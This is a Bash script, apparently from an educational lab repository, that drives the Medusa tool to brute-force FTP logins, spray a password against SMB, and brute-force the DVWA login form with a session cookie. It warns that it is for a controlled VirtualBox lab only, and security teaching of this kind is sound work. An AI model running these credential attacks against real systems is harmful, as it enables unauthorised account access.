#!/usr/bin/env bash
# Script educacional para demonstração dos cenários de teste com Medusa no laboratório DIO.
# Uso:
#   ./run_medusa_lab.sh ftp   <IP_DO_ALVO>
#   ./run_medusa_lab.sh smb   <IP_DO_ALVO> [SENHA_SPRAY]
#   ./run_medusa_lab.sh dvwa  <IP_DO_ALVO> <PHPSESSID>

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
USERS_FILE="${REPO_ROOT}/wordlists/users.txt"
PASS_FILE="${REPO_ROOT}/wordlists/passwords.txt"
DVWA_PASS_FILE="${REPO_ROOT}/wordlists/dvwa_passwords.txt"

usage() {
  cat <<EOF
Uso:
  $0 ftp  <IP_DO_ALVO>
  $0 smb  <IP_DO_ALVO> [SENHA_SPRAY]
  $0 dvwa <IP_DO_ALVO> <PHPSESSID>

Exemplos:
  $0 ftp  192.168.56.102
  $0 smb  192.168.56.102 password
  $0 dvwa 192.168.56.102 abc123sessionid

Aviso: Execute exclusivamente em laboratório controlado (VirtualBox Host-Only).
EOF
}

if [[ $# -lt 2 ]]; then
  usage
  exit 1
fi

if ! command -v medusa >/dev/null 2>&1; then
  echo "[!] Erro: 'medusa' não encontrado. No Kali Linux, instale com: sudo apt install medusa"
  exit 1
fi

MODE="$1"
TARGET_IP="$2"

case "${MODE}" in
  ftp)
    echo "[*] Executando força bruta simulada em FTP (${TARGET_IP})..."
    medusa -h "${TARGET_IP}" \
      -U "${USERS_FILE}" \
      -P "${PASS_FILE}" \
      -M ftp \
      -t 4
    ;;

  smb)
    SPRAY_PASS="${3:-password}"
    echo "[*] Executando password spraying simulado em SMB (${TARGET_IP}) com senha '${SPRAY_PASS}'..."
    medusa -h "${TARGET_IP}" \
      -U "${USERS_FILE}" \
      -p "${SPRAY_PASS}" \
      -M smbnt \
      -m GROUP:LOCAL \
      -t 2
    ;;

  dvwa)
    if [[ $# -lt 3 ]]; then
      echo "[!] Erro: informe o cookie PHPSESSID para o cenário DVWA."
      usage
      exit 1
    fi
    PHPSESSID="$3"
    echo "[*] Executando automação simulada no formulário DVWA (${TARGET_IP})..."
    medusa -h "${TARGET_IP}" \
      -u admin \
      -P "${DVWA_PASS_FILE}" \
      -M web-form \
      -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
      -m FORM-DATA:"get?username=&password=&Login=Login" \
      -m DENY-SIGNAL:"Username and/or password incorrect." \
      -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=${PHPSESSID}"
    ;;

  *)
    echo "[!] Modo inválido: ${MODE}"
    usage
    exit 1
    ;;
esac
